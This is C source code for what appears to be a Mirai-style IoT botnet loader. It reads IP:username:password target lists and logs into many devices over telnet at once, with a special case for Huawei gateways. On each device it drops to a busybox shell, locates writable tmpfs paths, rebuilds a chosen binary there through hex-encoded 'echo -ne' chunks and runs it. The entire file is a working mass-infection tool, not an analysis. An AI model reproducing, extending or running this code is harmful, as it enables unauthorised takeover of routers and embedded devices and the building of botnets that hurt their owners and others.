#define _GNU_SOURCE

#include <assert.h>
#include <stdio.h>
#include <stdlib.h>
#include <stdarg.h>
#include <unistd.h>
#include <string.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <signal.h>
#include <sys/time.h>
#include <sys/types.h>
#include <fcntl.h>
#include <ctype.h>
#include <errno.h>
#include <arpa/inet.h>
#include <netinet/ip.h>
#include <netinet/tcp.h>
#include <pthread.h>
#include <sys/epoll.h>
#include <glob.h>
#include <poll.h>
#include <stdint.h>
#include <time.h>


#define TOKEN           "/bin/busybox VDOSS"
#define TOKEN_VERIFY    "applet not found"
#define EXEC_VERIFY     "YESHELLO"

#define BYTES_PER_LINE      128
#define CHARS_PER_BYTE      5
#define MAX_SLICE_LENGTH    (BYTES_PER_LINE * CHARS_PER_BYTE)
#define MAX_STATE_FDS       (1024 * 100)
#define MAX_BINARY_SIZE     (4 * 1024 * 1024)

static struct in_addr bind_addr;
static unsigned char debug_mode = 0;
static int maxConnectedSockets = 0;

volatile int running_threads = 0;
volatile unsigned long found_srvs = 0;
volatile unsigned int bytes_sent = 0;
volatile unsigned long timed_out = 0;
volatile unsigned long login_done = 0;
volatile unsigned long failed_connect = 0;
volatile unsigned long remote_hangup = 0;
volatile unsigned int maxFDSaw = 0;
FILE *infd;
char *run_arg = NULL;

static int epollFD;

struct stateSlot_t
{
    int slotUsed;
    
    pthread_mutex_t mutex;
    
    unsigned char success;
    unsigned char is_open;
    unsigned char special;
    unsigned char got_prompt;
    
    uint8_t pathInd;
    
    uint16_t echoInd;
    
    int complete;
    uint32_t ip;
    
    int fd;
    time_t updatedAt;
    int reconnecting;
    
    unsigned char state;
    
    char path[5][32];
    char username[32];
    char password[32];
};

struct
{
    int num_slices;
    unsigned char **slices;
} binary;

struct stateSlot_t stateTable[MAX_STATE_FDS] = {0};

int matchPrompt(char *bufStr)
{
    size_t i, len, out = 0, end;
    char *tmpStr;
    unsigned char in_escape = 0;

    if (bufStr == NULL)
        return 0;
    len = strlen(bufStr);
    tmpStr = malloc(len + 1);
    if (tmpStr == NULL)
        return 0;

    // Copy printable text, dropping ANSI escape sequences.
    for (i = 0; i < len; i++)
    {
        unsigned char c = (unsigned char)bufStr[i];

        if (c == 0x1b)
            in_escape = 1;
        else if (in_escape && ((c >= 'A' && c <= 'Z') || (c >= 'a' && c <= 'z')))
            in_escape = 0;
        else if (!in_escape)
            tmpStr[out++] = (char)c;
    }
    tmpStr[out] = '\0';

    end = out;
    while (end > 0 && (tmpStr[end - 1] == '\0' || tmpStr[end - 1] == ' ' ||
                       tmpStr[end - 1] == '\r' || tmpStr[end - 1] == '\n'))
        end--;

    i = (end > 0 && strchr(":>%$#", tmpStr[end - 1]) != NULL) ? 1 : 0;
    free(tmpStr);
    return (int)i;
}

void hexDump(char *desc, void *addr, int len)
{
    int i;
    unsigned char buff[17];
    unsigned char *pc = (unsigned char*)addr;
    buff[0] = '\0';
    if (desc != NULL) printf ("%s:\n", desc);
    for (i = 0; i < len; i++) {
        if ((i % 16) == 0)
        {
            if (i != 0) printf ("  %s\n", buff);
            printf ("  %04x ", i);
        }
        printf (" %02x", pc[i]);
        if ((pc[i] < 0x20) || (pc[i] > 0x7e)) buff[i % 16] = '.';
        else buff[i % 16] = pc[i];
        buff[(i % 16) + 1] = '\0';
    }
    while ((i % 16) != 0)
    {
        printf ("   ");
        i++;
    }
    printf ("  %s\n", buff);
}

int log_recv(int sock, void *buf, int len, int flags)
{
    memset(buf, 0, len);
    int ret = recv(sock, buf, len, flags);
    if (ret > 0)
    {
        int i = 0;
        for(i = 0; i < ret; i++)
        {
            if (((char *)buf)[i] == 0x00)
            {
                ((char *)buf)[i] = 'A';
            }
        }
    }
    if (debug_mode)
    {
        char hex_buf[32] = {0};
        sprintf(hex_buf, "state %d - recv: %d", stateTable[sock].state, ret);
        if (ret != -1)
            hexDump(hex_buf, buf, ret);
        else
            printf("%s\n", hex_buf);
    }
    return ret;
        
}

int log_send(int sock, void *buf, int len, int flags)
{
    int sent = 0;

    if (debug_mode)
    {
        char hex_buf[32] = {0};
        snprintf(hex_buf, sizeof(hex_buf), "state %d - send: %d", stateTable[sock].state, len);
        hexDump(hex_buf, buf, len);
    }
    bytes_sent+=len;
    while (sent < len)
    {
        int ret = send(sock, (char *)buf + sent, len - sent, flags);
        if (ret > 0)
        {
            sent += ret;
            continue;
        }
        if (ret < 0 && errno == EINTR)
            continue;
        if (ret < 0 && (errno == EAGAIN || errno == EWOULDBLOCK))
        {
            struct pollfd pfd;
            int poll_ret;

            pfd.fd = sock;
            pfd.events = POLLOUT;
            pfd.revents = 0;
            poll_ret = poll(&pfd, 1, 2000);
            if (poll_ret > 0 && (pfd.revents & POLLOUT))
                continue;
            if (poll_ret < 0 && errno == EINTR)
                continue;
        }
        return -1;
    }
    return sent;
}

int sockprintf(int sock, char *formatStr, ...)
{
    char textBuffer[2048];
    va_list args;
    int n;

    va_start(args, formatStr);
    n = vsnprintf(textBuffer, sizeof(textBuffer), formatStr, args);
    va_end(args);
    if (n < 0 || (size_t)n >= sizeof(textBuffer))
        return -1;
    return log_send(sock, textBuffer, n, MSG_NOSIGNAL);
}

void *memmem(const void *l, size_t l_len, const void *s, size_t s_len)
{
    char *cur, *last;
    const char *cl = (const char *)l;
    const char *cs = (const char *)s;
    if (l_len == 0 || s_len == 0) 
        return NULL;

    if (l_len < s_len) 
        return NULL;

    if (s_len == 1) 
        return memchr(l, (int)*cs, l_len);

    last = (char *)cl + l_len - s_len;
    for (cur = (char *)cl; cur <= last; cur++)
        if (cur[0] == cs[0] && memcmp(cur, cs, s_len) == 0)
            return cur;

    return NULL;
}

void handle_remote_closed(int fd)
{
    (void)fd;
    remote_hangup++;
}

void handle_timeout(int fd)
{
    (void)fd;
    timed_out++;
}

void handle_failed_connect(int fd)
{
    (void)fd;
    failed_connect++;
}

void handle_found(int fd)
{
    (void)fd;
    /* 
    struct stateSlot_t *state = &stateTable[fd];
    
    struct sockaddr_in name;
    int namelen = (sizeof (struct sockaddr_in));

    getpeername(state->fd, &name, &namelen);
    
    FILE *fp = fopen("loaded.txt", "a");
    fprintf(outfd, "%d.%d.%d.%d:%s:%s:%s:%d:%d:%d\n",
        (name.sin_addr.s_addr & 0xff), 
        ((name.sin_addr.s_addr & (0xff << 8)) >> 8), 
        ((name.sin_addr.s_addr & (0xff << 16)) >> 16),
        ((name.sin_addr.s_addr & (0xff << 24)) >> 24), 
        
        state->username, 
        state->password, 
        state->path, 
        state->wget, 
        state->endianness, 
        state->arch
    );
    fclose(outfd);
    */
    
    found_srvs++;
}

void closeAndCleanup(int fd)
{
    if(stateTable[fd].slotUsed && stateTable[fd].fd == fd)
    {
        stateTable[fd].slotUsed = 0;
        stateTable[fd].state = 0;
        stateTable[fd].path[0][0] = 0;
        stateTable[fd].path[1][0] = 0;
        stateTable[fd].path[2][0] = 0;
        stateTable[fd].path[3][0] = 0;
        stateTable[fd].path[4][0] = 0;
        stateTable[fd].username[0] = 0;
        stateTable[fd].password[0] = 0;
        stateTable[fd].echoInd = 0;
        stateTable[fd].pathInd = 0;
        stateTable[fd].success = 0;
        stateTable[fd].special = 0;
        stateTable[fd].got_prompt = 0;
    
        if(stateTable[fd].is_open)
        {
            stateTable[fd].is_open = 0;
            
            shutdown(fd, SHUT_RDWR);
            struct linger linger;
            linger.l_onoff = 1;
            linger.l_linger = 0;
            setsockopt(fd, SOL_SOCKET, SO_LINGER, (char *) &linger, sizeof(linger));
            close(fd);
        }
    }
}

void updateAccessTime(int fd)
{
    if(stateTable[fd].slotUsed && stateTable[fd].fd == fd)
    {
        stateTable[fd].updatedAt = time(NULL);
    }
}

int getConnectedSockets(void)
{
    unsigned int q, i = 0;
    for(q = 0; q < maxFDSaw; q++) if(stateTable[q].slotUsed) i++;

    return (int)i;
}

static int mount_path_safe(const char *path)
{
    size_t i, len;

    if (path == NULL || path[0] != '/')
        return 0;
    len = strlen(path);
    if (len < 1 || len >= 32)
        return 0;
    for (i = 0; i < len; i++)
    {
        char c = path[i];
        if (!((c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z') ||
              (c >= '0' && c <= '9') || c == '/' || c == '.' || c == '_' || c == '-'))
            return 0;
    }
    return 1;
}

static int extract_mount_paths(char *buf, char paths[5][32])
{
    int count = 0;
    char *line = buf;

    while (line != NULL && *line != '\0' && count < 5)
    {
        char *next = strchr(line, '\n');
        char *fields[4];
        char *p = line;
        int n = 0;

        if (next != NULL)
            *next = '\0';
        while (*p != '\0' && n < 4)
        {
            while (*p == ' ' || *p == '\t')
                p++;
            if (*p == '\0')
                break;
            fields[n++] = p;
            while (*p != '\0' && *p != ' ' && *p != '\t')
                p++;
            if (*p != '\0')
                *p++ = '\0';
        }
        if (n >= 3 &&
            (strcmp(fields[2], "tmpfs") == 0 || strcmp(fields[2], "ramfs") == 0) &&
            mount_path_safe(fields[1]))
        {
            strcpy(paths[count++], fields[1]);
        }
        if (next == NULL)
            break;
        line = next + 1;
    }
    return count;
}

void *flood(void *par1)
{
    (void)par1;
    __sync_fetch_and_add(&running_threads, 1);

    char buf[10241] = {0};

    struct epoll_event pevents[25] = {0};
    int ret = 0, i = 0, got = 0, ii = 0;
    while((ret = epoll_wait( epollFD, pevents, 25, 10000 )) >= 0 || (ret == -1 && errno == EINTR))
    {
        if(ret == 0) continue;
        for(i = 0; i < ret; i++)
        {
            if((pevents[i].events & EPOLLERR) || (pevents[i].events & EPOLLHUP) || (pevents[i].events & EPOLLRDHUP) || (!(pevents[i].events & EPOLLIN) && !(pevents[i].events & EPOLLOUT)))
            {
                struct stateSlot_t *state = &stateTable[pevents[i].data.fd];
                if (state->state == 0) handle_failed_connect(state->fd);
                else handle_remote_closed(state->fd);
                pthread_mutex_lock(&state->mutex);
                closeAndCleanup(state->fd);
                pthread_mutex_unlock(&state->mutex);
            } else if(pevents[i].events & EPOLLIN)
            {
                int is_closed = 0;
                struct stateSlot_t *state = &stateTable[pevents[i].data.fd];
                
                memset(buf, 0, 10241);
                
                pthread_mutex_lock(&state->mutex);
                int old_state = state->state;
                
                got = 0;
                do
                {
                    if(state->state == 1)
                    {
                        if ((got = log_recv(state->fd, buf, 1, MSG_PEEK)) > 0 &&
                            (unsigned char)buf[0] == 0xFF)
                            state->state = 2;
                        
                        if (got > 0 && (unsigned char)buf[0] != 0xFF)
                            state->state = 3;
                    }

                    if (state->state == 2)
                    {
                        //from first peek
                        log_recv(state->fd, buf, 1, 0);
                        
                        got = log_recv(state->fd, buf + 1, 2, 0);
                        if (got == 2)
                        {
                            state->state = 1;
                            
                            if ((unsigned char)buf[1] == 0xFD && (unsigned char)buf[2] == 31)
                            {
                                unsigned char tmp1[3] = {255, 251, 31};
                                log_send(state->fd, tmp1, 3, MSG_NOSIGNAL);
                                unsigned char tmp2[9] = {255, 250, 31, 0, 80, 0, 24, 255, 240};
                                log_send(state->fd, tmp2, 9, MSG_NOSIGNAL);
                                continue;
                            }
                            
                            for (ii = 0; ii < 3; ii++)
                            {
                                    if ((unsigned char)buf[ii] == 0xFD) buf[ii] = (char)0xFC;
                                    else if ((unsigned char)buf[ii] == 0xFB) buf[ii] = (char)0xFD;
                            }
                            log_send(state->fd, buf, 3, MSG_NOSIGNAL);
                        }
                    }
                } while(got > 0 && state->state != 3);
                
                if (state->state == 3)
                {
                    while ((got = log_recv(state->fd, buf, 10240, 0)) > 0)
                    {
                        //special case for huawei
                        if (memmem(buf, got, "Huawei Home Gateway", 19) != NULL)
                            state->special = 1;
                        
                        if (memmem(buf, got, "BusyBox", 7) != NULL)
                        {
                            state->got_prompt = 1;
                            
                            //maybe we are logged in already? LOL
                            sockprintf(state->fd, "enable\r\n");
                            state->state = 7;
                            break;
                        }
                        
                        if (memmem(buf, got, "ogin", 4) != NULL || memmem(buf, got, "sername", 7) != NULL || matchPrompt(buf))
                        {
                            state->got_prompt = 1;
                            
                            sockprintf(state->fd, "%s\r\n", state->username);
                            state->state = 4;
                            break;
                        }
                    }
                }
                
                if (state->state == 4)
                {
                    while ((got = log_recv(state->fd, buf, 10240, 0)) > 0)
                    {
                        if (memmem(buf, got, "assword", 7) != NULL || matchPrompt(buf))
                        {
                            sockprintf(state->fd, "%s\r\n", state->password);
                            state->state = 5;
                            break;
                        }
                    }
                }
                
                if (state->state == 5)
                {
                    while ((got = log_recv(state->fd, buf, 10240, 0)) > 0)
                    {
                        if (strcasestr(buf, "access denied") != NULL || strcasestr(buf, "invalid password") != NULL || strcasestr(buf, "login incorrect") != NULL || strcasestr(buf, "password is wrong") != NULL)
                        {
                            //bad login. reconnect and retry
                            state->state = 254;
                            break;
                        }
                        
                        if (strcasestr(buf, "BusyBox") != NULL || matchPrompt(buf))
                        {
                            //REASONABLY sure we got a good login.
                            sockprintf(state->fd, "enable\r\n");
                            state->state = 6;
                            break;
                        }
                    }
                }
                
                if (state->state == 6)
                {
                    while ((got = log_recv(state->fd, buf, 10240, 0)) > 0)
                    {
                        sockprintf(state->fd, "shell\r\n");
                        state->state = 7;
                        break;
                    }
                }
                
                if (state->state == 7)
                {
                    while ((got = log_recv(state->fd, buf, 10240, 0)) > 0)
                    {
                        sockprintf(state->fd, "sh\r\n");
                        if (state->special == 1)
                        {
                            state->state = 250;
                        } else {
                            state->state = 8;
                        }
                        break;
                    }
                }
                
                if (state->state == 8)
                {
                    while ((got = log_recv(state->fd, buf, 10240, 0)) > 0)
                    {
                        if (matchPrompt(buf))
                        {
                            sockprintf(state->fd, "%s\r\n", TOKEN);
                            state->state = 9;
                            break;
                        }
                    }
                }
                
                if (state->state == 9)
                {
                    while ((got = log_recv(state->fd, buf, 10240, 0)) > 0)
                    {
                        if (strcasestr(buf, TOKEN_VERIFY) != NULL && matchPrompt(buf))
                        {
                            sockprintf(state->fd, "cat /proc/mounts\r\n");
                            state->state = 10;
                            break;
                        }
                    }
                }
                
                if (state->state == 10)
                {
                    while ((got = log_recv(state->fd, buf, 10240, 0)) > 0)
                    {
                        if (strstr(buf, "tmpfs") != NULL || strstr(buf, "ramfs") != NULL || matchPrompt(buf))
                        {
                            if (extract_mount_paths(buf, state->path) == 0)
                                strcpy(state->path[0], "/var/run");
                            state->pathInd = 0;
                            sockprintf(state->fd, "/bin/busybox mkdir -p %s; /bin/busybox rm %s/a; /bin/busybox cp -f /bin/sh %s/a && /bin/busybox VDOSS\r\n", state->path[0], state->path[0], state->path[0]);
                            state->state = 100;
                            break;
                        }
                    }
                }
                
                if (state->state == 100)
                {
                    while ((got = log_recv(state->fd, buf, 10240, 0)) > 0)
                    {
                        if (strcasestr(buf, "applet not found") != NULL)
                        {
                            sockprintf(state->fd, "/bin/busybox echo -ne '' > %s/a && /bin/busybox VDOSS\r\n", state->path[state->pathInd]);
                            state->state = 101;
                            break;
                        } else if (matchPrompt(buf))
                        {
                            state->pathInd++;
                            if (state->pathInd == 5 || strlen(state->path[state->pathInd]) == 0)
                            {
                                strcpy(state->path[0], "/var/run");
                                state->pathInd = 0;
                                sockprintf(state->fd, "/bin/busybox echo -ne '' > %s/a && /bin/busybox VDOSS\r\n", state->path[state->pathInd]);
                                state->state = 101;
                                break;
                            }
                            sockprintf(state->fd, "/bin/busybox mkdir -p %s; /bin/busybox rm %s/a; /bin/busybox cp -f /bin/sh %s/a && /bin/busybox VDOSS\r\n", state->path[state->pathInd], state->path[state->pathInd], state->path[state->pathInd]);
                            break;
                        }
                    }
                }
                
                if (state->state == 101)
                {
                    while ((got = log_recv(state->fd, buf, 10240, 0)) > 0)
                    {
                        if (strcasestr(buf, "applet not found") != NULL)
                        {
                            sockprintf(state->fd, "/bin/busybox echo -ne %s >> %s/a && /bin/busybox VDOSS\r\n", binary.slices[state->echoInd++], state->path[state->pathInd]);
                            if (state->echoInd == binary.num_slices) state->state = 102;
                            else state->state = 101;
                            break;
                        }
                    }
                }
                
                if (state->state == 102)
                {
                    while ((got = log_recv(state->fd, buf, 10240, 0)) > 0)
                    {
                        if (strcasestr(buf, "applet not found") != NULL)
                        {
                            sockprintf(state->fd, "%s/a %s; /bin/busybox VDOSS\r\n", state->path[state->pathInd], run_arg);
                            state->state = 103;
                            break;
                        }
                    }
                }
                
                if (state->state == 103)
                {
                    while ((got = log_recv(state->fd, buf, 10240, 0)) > 0)
                    {
                        if (strcasestr(buf, "applet not found") != NULL)
                        {
                            state->state = 255;
                            break;
                        }
                    }
                }
                
                if (state->state == 250)
                {
                    while ((got = log_recv(state->fd, buf, 10240, 0)) > 0)
                    {
                        if (matchPrompt(buf))
                        {
                            sockprintf(state->fd, "show text /proc/self/environ\r\n");
                            state->state = 251;
                            break;
                        }
                    }
                }
                
                if (state->state == 251)
                {
                    while ((got = log_recv(state->fd, buf, 10240, 0)) > 0)
                    {
                        if (memmem(buf, got, "\0\0\0\0\0\0\0\0\0\0\0\0\0\0\0\0", 16) != NULL || matchPrompt(buf))
                        {
                            sockprintf(state->fd, "export PS1=\"prompt>\"\r\n");
                            state->state = 8;
                            break;
                        }
                    }
                }
                
                //reconnect and retry
                if (state->state == 254)
                {
                    closeAndCleanup(state->fd); 
                    is_closed = 1;
                }
                
                if (state->state == 255)
                {
                    if (state->success)
                    {
                        handle_found(state->fd);
                    }
                    closeAndCleanup(state->fd); 
                    is_closed = 1;
                }
                
                if (state->slotUsed && (old_state != state->state || state->state == 101))
                    updateAccessTime(state->fd);
                
                pthread_mutex_unlock(&state->mutex);
                
                if (!is_closed)
                {
                    struct epoll_event event = {0};
                    event.data.fd = state->fd;
                    event.events = EPOLLIN | EPOLLRDHUP | EPOLLET | EPOLLONESHOT;
                    epoll_ctl(epollFD, EPOLL_CTL_MOD, state->fd, &event);
                }
            } else if(pevents[i].events & EPOLLOUT)
            {   
                struct stateSlot_t *state = &stateTable[pevents[i].data.fd];
                
                pthread_mutex_lock(&state->mutex);
                if(state->state == 0)
                {
                    int so_error = 0;
                    socklen_t len = sizeof(so_error);
                    getsockopt(state->fd, SOL_SOCKET, SO_ERROR, &so_error, &len);
                    if (so_error) {  handle_failed_connect(state->fd); closeAndCleanup(state->fd); pthread_mutex_unlock(&state->mutex); continue; }
                    
                    state->state = 1;
                    
                    pevents[i].events = EPOLLIN | EPOLLRDHUP | EPOLLET | EPOLLONESHOT;
                    epoll_ctl(epollFD, EPOLL_CTL_MOD, state->fd, &pevents[i]);
                } else {
                    printf("wrong state on connect epoll: %d\n", state->fd);
                    closeAndCleanup(state->fd);
                }
                pthread_mutex_unlock(&state->mutex);
            }
        }
    }

    __sync_fetch_and_sub(&running_threads, 1);

    return NULL;
}

void sighandler(int sig)
{
    (void)sig;
    printf("\nctrl-c\n");
    exit(0);
}

void chomp(char *s)
{
    while(*s && *s != '\n' && *s != '\r') s++;
    *s = 0;
}

static int credential_ok(const char *value, size_t max_len)
{
    size_t i, len;

    if (value == NULL)
        return 0;
    len = strlen(value);
    if (len >= max_len)
        return 0;
    for (i = 0; i < len; i++)
    {
        unsigned char c = (unsigned char)value[i];
        if (c < 0x20 || c == 0x7f)
            return 0;
    }
    return 1;
}

static int run_arg_ok(const char *value)
{
    size_t i, len;

    if (value == NULL)
        return 0;
    len = strlen(value);
    if (len == 0 || len > 63)
        return 0;
    for (i = 0; i < len; i++)
    {
        char c = value[i];
        if (!((c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z') ||
              (c >= '0' && c <= '9') || c == '.' || c == '_' || c == '-'))
            return 0;
    }
    return 1;
}

static int parse_target_line(char *line, struct sockaddr_in *dest,
                             char *username, size_t username_size,
                             char *password, size_t password_size)
{
    char *first, *second;
    size_t ulen, plen;

    chomp(line);
    first = strchr(line, ':');
    if (first == NULL)
        return 0;
    *first = '\0';
    second = strchr(first + 1, ':');
    if (second == NULL)
        return 0;
    *second = '\0';

    memset(dest, 0, sizeof(*dest));
    dest->sin_family = AF_INET;
    dest->sin_port = htons(23);
    if (inet_pton(AF_INET, line, &dest->sin_addr) != 1)
        return 0;

    ulen = strlen(first + 1);
    plen = strlen(second + 1);
    if (ulen >= username_size || plen >= password_size ||
        !credential_ok(first + 1, username_size) ||
        !credential_ok(second + 1, password_size))
        return 0;
    memcpy(username, first + 1, ulen + 1);
    memcpy(password, second + 1, plen + 1);
    return 1;
}

static int open_bound_socket(void)
{
    int attempt;

    for (attempt = 0; attempt < 5; attempt++)
    {
        struct sockaddr_in my_addr;
        int fd = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
        int flags;
        int one = 1;

        if (fd < 0)
            return -1;
        fcntl(fd, F_SETFD, FD_CLOEXEC);
        flags = fcntl(fd, F_GETFL, 0);
        if (flags < 0 || fcntl(fd, F_SETFL, flags | O_NONBLOCK) < 0)
        {
            close(fd);
            return -1;
        }
        setsockopt(fd, IPPROTO_TCP, TCP_NODELAY, (char *)&one, sizeof(one));

        memset(&my_addr, 0, sizeof(my_addr));
        my_addr.sin_family = AF_INET;
        my_addr.sin_addr = bind_addr;
        my_addr.sin_port = 0; /* kernel selects a unique ephemeral port */
        if (bind(fd, (struct sockaddr *)&my_addr, sizeof(my_addr)) == 0)
            return fd;
        close(fd);
    }
    return -1;
}

static void expire_stale_connections(void)
{
    time_t now = time(NULL);
    unsigned int q;
    unsigned int limit = maxFDSaw;

    if (limit > MAX_STATE_FDS)
        limit = MAX_STATE_FDS;
    for (q = 0; q < limit; q++)
    {
        pthread_mutex_lock(&stateTable[q].mutex);
        if (stateTable[q].slotUsed && now > stateTable[q].updatedAt + 60 &&
            stateTable[q].reconnecting == 0)
        {
            if (stateTable[q].state == 0)
                handle_failed_connect(stateTable[q].fd);
            else
                handle_timeout(stateTable[q].fd);
            closeAndCleanup(stateTable[q].fd);
        }
        pthread_mutex_unlock(&stateTable[q].mutex);
    }
}

void *loader(void *threadCount)
{
    char line[1024];
    char username[32], password[32];

    (void)threadCount;
    memset(line, 0, sizeof(line));

    while (fgets(line, sizeof(line), infd) != NULL)
    {
        size_t len = strlen(line);
        struct sockaddr_in dest;
        int fd, res;
        struct epoll_event event;

        if (len == sizeof(line) - 1 && line[len - 1] != '\n')
        {
            int ch;
            while ((ch = fgetc(infd)) != '\n' && ch != EOF)
                ;
            continue;
        }

        while (getConnectedSockets() >= maxConnectedSockets)
        {
            expire_stale_connections();
            usleep(100000);
        }

        if (!parse_target_line(line, &dest, username, sizeof(username),
                               password, sizeof(password)))
            continue;

        fd = open_bound_socket();
        if (fd < 0)
            continue;
        if (fd >= MAX_STATE_FDS)
        {
            close(fd);
            continue;
        }

        res = connect(fd, (struct sockaddr *)&dest, sizeof(dest));
        if (res < 0 && errno != EINPROGRESS)
        {
            close(fd);
            continue;
        }
        if ((unsigned int)fd + 1 > maxFDSaw)
            maxFDSaw = (unsigned int)fd + 1;

        pthread_mutex_lock(&stateTable[fd].mutex);
        if (!stateTable[fd].slotUsed)
        {
            stateTable[fd].fd = fd;
            stateTable[fd].updatedAt = time(NULL);
            stateTable[fd].slotUsed = 1;
            stateTable[fd].state = 0;
            stateTable[fd].is_open = 1;
            stateTable[fd].special = 0;
            stateTable[fd].reconnecting = 0;
            stateTable[fd].pathInd = 0;
            stateTable[fd].echoInd = 0;
            memcpy(stateTable[fd].username, username, strlen(username) + 1);
            memcpy(stateTable[fd].password, password, strlen(password) + 1);
        }
        else
        {
            pthread_mutex_unlock(&stateTable[fd].mutex);
            close(fd);
            continue;
        }
        pthread_mutex_unlock(&stateTable[fd].mutex);

        memset(&event, 0, sizeof(event));
        event.data.fd = fd;
        event.events = EPOLLOUT | EPOLLRDHUP | EPOLLET | EPOLLONESHOT;
        if (epoll_ctl(epollFD, EPOLL_CTL_ADD, fd, &event) != 0)
        {
            pthread_mutex_lock(&stateTable[fd].mutex);
            closeAndCleanup(fd);
            pthread_mutex_unlock(&stateTable[fd].mutex);
            continue;
        }
    }

    printf("done reading input file.\n");

    for (;;)
    {
        expire_stale_connections();
        sleep(1);
    }
}

int load_binary(char *path)
{
    int fd, size = 0, i, slice = 0;
    unsigned char rbuf[BYTES_PER_LINE];
    ssize_t got;

    if ((fd = open(path, O_RDONLY)) == -1)
    {
        perror("open binary");
        return -1;
    }
    while ((got = read(fd, rbuf, sizeof(rbuf))) > 0)
    {
        if (size > MAX_BINARY_SIZE - (int)got)
        {
            fprintf(stderr, "Binary exceeds %d bytes\n", MAX_BINARY_SIZE);
            close(fd);
            return -1;
        }
        size += (int)got;
    }
    if (got < 0)
    {
        perror("read binary");
        close(fd);
        return -1;
    }
    close(fd);
    if (size == 0)
        return -1;

    binary.num_slices = (size + BYTES_PER_LINE - 1) / BYTES_PER_LINE;
    binary.slices = calloc((size_t)binary.num_slices, sizeof(unsigned char *));
    if (binary.slices == NULL)
        return -1;

    if ((fd = open(path, O_RDONLY)) == -1)
        return -1;
    for (slice = 0; slice < binary.num_slices; slice++)
    {
        unsigned char *encoded = calloc(1, MAX_SLICE_LENGTH + 1);
        int pos = 0;

        if (encoded == NULL)
        {
            close(fd);
            return -1;
        }
        got = read(fd, rbuf, BYTES_PER_LINE);
        if (got <= 0)
        {
            free(encoded);
            close(fd);
            return -1;
        }
        for (i = 0; i < got; i++)
            pos += snprintf((char *)encoded + pos, (size_t)(MAX_SLICE_LENGTH + 1 - pos),
                            "\\\\x%02X", rbuf[i]);
        binary.slices[slice] = encoded;
    }
    close(fd);
    return 0;
}

static int parse_positive_int(const char *text, int min, int max, int *out)
{
    char *end = NULL;
    long value;

    if (text == NULL || *text == '\0')
        return 0;
    errno = 0;
    value = strtol(text, &end, 10);
    if (errno != 0 || end == text || *end != '\0' || value < min || value > max)
        return 0;
    *out = (int)value;
    return 1;
}

int main(int argc, char *argv[])
{
    int threads, i;
    char timeText[100];
    time_t now;
    struct tm *t;

    if (argc != 7 && argc != 8)
    {
        fprintf(stderr, "Invalid parameters!\n");
        fprintf(stderr, "Usage: %s <bind ip> <input file> <file_to_load> <argument> <threads> <connections> [debug]\n", argv[0]);
        return 1;
    }
    if (inet_pton(AF_INET, argv[1], &bind_addr) != 1)
    {
        fprintf(stderr, "Invalid bind IPv4 address: %s\n", argv[1]);
        return 1;
    }
    if (!run_arg_ok(argv[4]))
    {
        fprintf(stderr, "Argument must match [A-Za-z0-9._-]{1,63}\n");
        return 1;
    }
    if (!parse_positive_int(argv[5], 1, 64, &threads) ||
        !parse_positive_int(argv[6], 1, MAX_STATE_FDS, &maxConnectedSockets))
    {
        fprintf(stderr, "Invalid thread or connection count\n");
        return 1;
    }

    signal(SIGPIPE, SIG_IGN);
    signal(SIGINT, sighandler);

    infd = fopen(argv[2], "r");
    if (infd == NULL)
    {
        perror("fopen input");
        return 1;
    }

    epollFD = epoll_create1(EPOLL_CLOEXEC);
    if (epollFD < 0)
    {
        perror("epoll_create1");
        return 1;
    }
    for (i = 0; i < MAX_STATE_FDS; i++)
    {
        if (pthread_mutex_init(&stateTable[i].mutex, NULL) != 0)
        {
            fprintf(stderr, "Failed to initialize state mutex %d\n", i);
            return 1;
        }
    }

    if (load_binary(argv[3]) != 0)
    {
        fprintf(stderr, "Failed to load binary %s\n", argv[3]);
        return 1;
    }
    run_arg = argv[4];
    debug_mode = (argc == 8);

    {
        pthread_t thread;
        if (pthread_create(&thread, NULL, loader, NULL) != 0)
        {
            perror("pthread_create loader");
            return 1;
        }
        pthread_detach(thread);
    }

    for (i = 0; i < threads; i++)
    {
        pthread_t thread;
        if (pthread_create(&thread, NULL, flood, NULL) != 0)
        {
            perror("pthread_create flood");
            return 1;
        }
        pthread_detach(thread);
    }

    now = time(NULL);
    t = localtime(&now);
    if (t != NULL)
        strftime(timeText, sizeof(timeText), "%d %b %Y %l:%M %p %Z", t);
    else
        snprintf(timeText, sizeof(timeText), "unknown time");

    printf("Starting Scan at %s\n", timeText);
    printf("%-16s%-16s%-16s%-16s%-16s%-16s%-16s%s\n",
           "Loaded", "State Timeout", "No Connect", "Closed Us",
           "Logins Tried", "B/s", "Connected", "Running Thrds");

    sleep(1);

    while (debug_mode || running_threads > 0)
    {
        printf("\r%-15lu|%-15lu|%-15lu|%-15lu|%-15lu|%-15u|%-15d|%-15d",
               found_srvs, timed_out, failed_connect, remote_hangup, login_done,
               bytes_sent, getConnectedSockets(), running_threads);
        fflush(stdout);
        bytes_sent = 0;
        sleep(1);
    }
    printf("\n");

    now = time(NULL);
    t = localtime(&now);
    if (t != NULL)
        strftime(timeText, sizeof(timeText), "%d %b %Y %l:%M %p %Z", t);
    else
        snprintf(timeText, sizeof(timeText), "unknown time");
    printf("Scan finished at %s\n", timeText);
    return 0;
}
